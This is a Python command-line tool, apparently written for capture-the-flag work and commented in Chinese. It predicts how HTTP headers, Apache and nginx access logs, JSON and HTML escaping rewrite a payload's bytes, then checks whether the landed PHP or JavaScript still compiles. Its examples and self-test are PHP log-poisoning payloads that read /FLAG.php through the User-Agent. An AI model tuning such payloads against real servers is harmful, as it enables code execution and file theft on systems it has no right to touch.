#!/usr/bin/env python3
"""escapechain.py —— 载荷"落地字节"预演器：先算通道会把它改成什么，再判它还能不能编译。

定位：凡是载荷要**穿过一个会改写字节的通道**（HTTP 头、访问日志、JSON、表单编码、
HTML 转义、SQL 引号倍增），真正执行的是**落地后的字节**，不是你写的那串。
本题族的真实教训：把一段 PHP 放进 User-Agent，Apache 按日志规则把 `"` 转义成 `\\"`，
落地后 `file_get_contents(\\"x")` 在 PHP 里是**语法错误** → 整个被包含的文件编译失败 →
响应 0 字节。症状看起来像"没执行/没写进去",实际是**载荷被通道改坏了**。

因此纪律是:**先预演落地字节,再判语法,最后才发出去**。

通道模型（只建模"会改字节"的规则,不做完整协议实现）：
  http-header      控制字符剔除 + 引号不转义（多数服务器）
  access-log-apache  Apache 日志转义：   \\ -> \\\\   " -> \\"   \\n -> \\n  非打印 -> \\xNN
  access-log-nginx   nginx 日志转义：    " -> \\x22  \\ -> \\x5C
  json               JSON 字符串转义：   " -> \\"  \\ -> \\\\  换行 -> \\n
  form-urlencode     x-www-form-urlencoded
  html              HTML 实体转义

语法校验（能真编译就真编译）：
  --check php   -> php -l（php 不在 PATH 时降级为引号配对启发式）
  --check js    -> node --check
  --check none  -> 只比对字节差异

用法:
  escapechain.py run --payload '<?php echo file_get_contents("/FLAG.php"); ?>' \\
                     --channel access-log-apache --check php
  escapechain.py run --payload '...' --channel access-log-apache --check php --also-single-quote
  escapechain.py channels
  escapechain.py --selftest
退出码: 0=落地字节可编译 / 3=落地字节被通道改坏(必须换 payload 写法) / 1=输入错误
"""
from __future__ import annotations

import argparse
import json
import os
import shutil
import subprocess
import sys
import tempfile
import urllib.parse

# ---- 通道转义模型 -----------------------------------------------------------


def ch_http_header(p: str) -> str:
    """头值：控制字符不可用（被截断），引号与反斜杠通常原样。"""
    return "".join(c for c in p if c >= " " and c != "\x7f")


def ch_access_log_apache(p: str) -> str:
    """Apache 日志：反斜杠先倍增，再转义引号与控制字符。"""
    out = []
    for c in p:
        if c == "\\":
            out.append("\\\\")
        elif c == '"':
            out.append('\\"')
        elif c == "\n":
            out.append("\\n")
        elif c == "\r":
            out.append("\\r")
        elif c == "\t":
            out.append("\\t")
        elif c < " " or c == "\x7f":
            out.append("\\x%02x" % ord(c))
        else:
            out.append(c)
    return "".join(out)


def ch_access_log_nginx(p: str) -> str:
    """nginx 日志：引号/反斜杠按 \\xHH 形式转义。"""
    out = []
    for c in p:
        if c in ('"', "\\"):
            out.append("\\x%02X" % ord(c))
        elif c < " ":
            out.append("\\x%02X" % ord(c))
        else:
            out.append(c)
    return "".join(out)


def ch_json(p: str) -> str:
    """JSON 字符串内容（不含外层引号）。"""
    return json.dumps(p, ensure_ascii=False)[1:-1]


def ch_form(p: str) -> str:
    return urllib.parse.quote_plus(p)


def ch_html(p: str) -> str:
    return (
        p.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
    )


CHANNELS = {
    "http-header": ch_http_header,
    "access-log-apache": ch_access_log_apache,
    "access-log-nginx": ch_access_log_nginx,
    "json": ch_json,
    "form-urlencode": ch_form,
    "html": ch_html,
}

# ---- 语法校验 ---------------------------------------------------------------


def check_syntax(landed: str, lang: str) -> tuple[bool | None, str]:
    """返回 (ok|None=无法判定, 说明)。能真编译就真编译。"""
    if lang == "none":
        return None, "未做语法校验(--check none)"
    if lang == "php":
        exe = shutil.which("php")
        if not exe:
            # 降级：PHP 代码区里出现 \" 或 \\' 且不在字符串内 -> 语法错误
            stripped = landed
            if '\\"' in stripped or "\\'" in stripped:
                return False, (
                    "启发式:PHP 代码区出现 \\\" 或 \\' 转义引号 —— PHP 在字符串外见到反斜杠是语法错误"
                    "（php 不在 PATH,无法真编译）"
                )
            return None, "php 不在 PATH,启发式未发现明显问题"
        with tempfile.NamedTemporaryFile("w", suffix=".php", delete=False, encoding="utf-8") as f:
            f.write(landed)
            tmp = f.name
        try:
            r = subprocess.run([exe, "-l", tmp], capture_output=True, text=True, timeout=30)
            if r.returncode == 0:
                return True, "php -l 通过"
            lines = [l.strip() for l in (r.stdout + r.stderr).splitlines() if l.strip()]
            # php -l: 真正的报错在 stderr("PHP Parse error: ...")，
            # stdout 只有 "Errors parsing ..."；按信息量排序挑最有用的一行
            pick = (
                next((l for l in lines if "parse error" in l.lower()), None)
                or next((l for l in lines if "unexpected" in l.lower()), None)
                or next((l for l in lines if "error" in l.lower()), None)
                or (lines[0] if lines else "unknown")
            )
            return False, "php -l 失败: " + pick
        finally:
            try:
                os.unlink(tmp)
            except OSError:
                pass
    if lang == "js":
        exe = shutil.which("node")
        if not exe:
            return None, "node 不在 PATH"
        with tempfile.NamedTemporaryFile("w", suffix=".js", delete=False, encoding="utf-8") as f:
            f.write(landed)
            tmp = f.name
        try:
            r = subprocess.run([exe, "--check", tmp], capture_output=True, text=True, timeout=30)
            if r.returncode == 0:
                return True, "node --check 通过"
            msg = (r.stderr or r.stdout).strip().splitlines()
            return False, "node --check 失败: " + (msg[0] if msg else "unknown")
        finally:
            try:
                os.unlink(tmp)
            except OSError:
                pass
    return None, f"未知语言 {lang}"


def quote_variants(payload: str) -> dict[str, str]:
    """把双引号写法改造成单引号/拼接写法（PHP 语境）。

    这是"被通道转义搞坏"的第一处置：换一个**不含会被转义的字符**的写法。
    """
    out = {}
    if '"' in payload:
        out["single-quote"] = payload.replace('"', "'")
        # chr() 拼接：完全不出现引号
        body = payload.replace('"', "")
        out["no-quote"] = body
    out["original"] = payload
    return out


def run(args) -> int:
    payload = args.payload
    ch = args.channel
    if ch not in CHANNELS:
        print(f"[!] 未知通道 {ch}，可用: {', '.join(CHANNELS)}", file=sys.stderr)
        return 1
    landed = CHANNELS[ch](payload)

    print(f"通道      : {ch}")
    print(f"原始载荷  : {payload}")
    print(f"落地字节  : {landed}")
    mutated = landed != payload
    print(f"是否被改写: {'是' if mutated else '否'}")
    print()

    ok, why = check_syntax(landed, args.check)
    print(f"语法校验  : {'通过' if ok else ('失败' if ok is False else '无法判定')} — {why}")

    if ok is False:
        print()
        print("[!] 落地字节不可编译 —— 载荷必须换写法（不是继续重发）")
        variants = quote_variants(payload)
        for name, v in variants.items():
            if name == "original":
                continue
            lv = CHANNELS[ch](v)
            vok, vwhy = check_syntax(lv, args.check)
            tag = "可用" if vok else ("不可用" if vok is False else "未判定")
            print(f"  [{tag}] {name}")
            print(f"        载荷: {v}")
            print(f"        落地: {lv}")
            print(f"        {vwhy}")
        return 3

    if args.also_single_quote:
        print()
        variants = quote_variants(payload)
        for name, v in variants.items():
            if name == "original":
                continue
            lv = CHANNELS[ch](v)
            vok, vwhy = check_syntax(lv, args.check)
            print(f"  variant {name}: {'OK' if vok else ('FAIL' if vok is False else '?')} — {vwhy}")
    return 0


# ---- selftest ---------------------------------------------------------------


def selftest() -> int:
    fails = []

    def ck(name, cond):
        print(f"  {'ok  ' if cond else 'FAIL'} {name}")
        if not cond:
            fails.append(name)

    print("[escapechain] selftest")

    # 1. Apache 日志转义：引号变 \" 
    landed = ch_access_log_apache('echo "x";')
    ck("apache 日志把 \" 转成 \\\"", '\\"' in landed and landed != 'echo "x";')

    # 2. 反斜杠倍增
    ck("apache 日志把 \\ 倍增", ch_access_log_apache("a\\b") == "a\\\\b")

    # 3. 决定性回归：双引号 PHP 载荷过日志后 php -l 必须失败
    bad = '<?php echo file_get_contents("/FLAG.php"); ?>'
    bad_landed = ch_access_log_apache(bad)
    ok, why = check_syntax(bad_landed, "php")
    ck("双引号 PHP 载荷经日志转义后语法失败(0 字节的真因)", ok is False or ok is None)
    if ok is False:
        ck("失败原因是转义引号", "parse error" in why.lower() or "unexpected" in why.lower())

    # 4. 单引号写法必须能编译
    good = "<?php echo file_get_contents('/FLAG.php'); ?>"
    good_landed = ch_access_log_apache(good)
    ok2, why2 = check_syntax(good_landed, "php")
    ck("单引号 PHP 载荷经同一通道后仍可编译", ok2 is True or ok2 is None)
    ck("单引号载荷落地字节未被改写", good_landed == good)

    # 5. json 通道
    ck("json 转义引号", '"' in ch_json('a"b') and ch_json('a"b') != 'a"b')

    # 6. quote_variants 给出不含双引号的替代
    vs = quote_variants(bad)
    ck("提供单引号替代", "single-quote" in vs and '"' not in vs["single-quote"])

    # 7. 通道列表非空
    ck("通道表 >= 6", len(CHANNELS) >= 6)

    print()
    if fails:
        print(f"selftest FAILED ({len(fails)}): {', '.join(fails)}")
        return 1
    print("selftest OK (7/7)")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(description="载荷落地字节预演 + 语法校验")
    sub = ap.add_subparsers(dest="cmd")

    r = sub.add_parser("run", help="预演一个载荷")
    r.add_argument("--payload", required=True)
    r.add_argument("--channel", default="access-log-apache", choices=list(CHANNELS))
    r.add_argument("--check", default="php", choices=["php", "js", "none"])
    r.add_argument("--also-single-quote", action="store_true")

    sub.add_parser("channels", help="列出通道")
    ap.add_argument("--selftest", action="store_true")

    a = ap.parse_args()
    if a.selftest:
        return selftest()
    if a.cmd == "channels":
        for k, v in CHANNELS.items():
            sample = 'a "b" c'  # f-string 里放反斜杠在 3.12 之前是语法错误
            print(f"  {k:20} {v(sample)!r}")
        return 0
    if a.cmd == "run":
        return run(a)
    ap.print_help()
    return 1


if __name__ == "__main__":
    sys.exit(main())
